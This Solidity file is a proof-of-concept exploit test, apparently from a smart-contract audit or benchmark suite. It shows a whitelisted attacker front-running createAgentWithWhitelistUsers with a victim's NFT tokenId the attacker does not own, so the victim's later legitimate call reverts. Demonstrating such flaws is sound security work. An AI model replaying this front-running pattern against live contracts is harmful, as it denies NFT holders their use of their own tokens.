// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L03_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xBEEF);
    address victim2 = address(0xCAFE);
    address attacker = address(0xA11CE);
    uint256 constant TOKEN_ID = 42;
    uint256 constant TOKEN_ID2 = 43;
    string constant PROPOSAL = "base64proposal";
    string constant URL = "https://app.crestal.network";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
        nft.mint(victim2, TOKEN_ID2);
        blueprint.addWhitelistAddress(attacker);
        blueprint.addWhitelistAddress(victim);
        blueprint.addWhitelistAddress(victim2);
    }

    function _data(bytes32 pid, uint256 tokenId) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            pid, PROPOSAL, address(0), URL, tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        _victim(victim);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();

        // Before probe: legitimate whitelisted user creates an agent with their own NFT
        vm.prank(victim2);
        (bool okBefore,) = _probe("whitelistAgentCreation", address(blueprint), _data(keccak256("pid2"), TOKEN_ID2));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs victim's createAgentWithWhitelistUsers with victim's tokenId
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(_data(keccak256("pidAttack"), TOKEN_ID));
        assertTrue(ok, "attacker failed to consume tokenId without owning NFT");
        bytes32 reqId = abi.decode(ret, (bytes32));
        assertTrue(reqId != bytes32(0), "no request created");
        assertEq(uint256(blueprint.nftTokenIdMap(TOKEN_ID)), 2, "tokenId not consumed");

        // After probe: victim's fresh legitimate operation with the consumed tokenId now reverts
        vm.prank(victim);
        (bool okAfter,) = _probe("whitelistAgentCreation", address(blueprint), _data(keccak256("pid3"), TOKEN_ID));
        assertFalse(okAfter, "after probe should revert");
    }
}
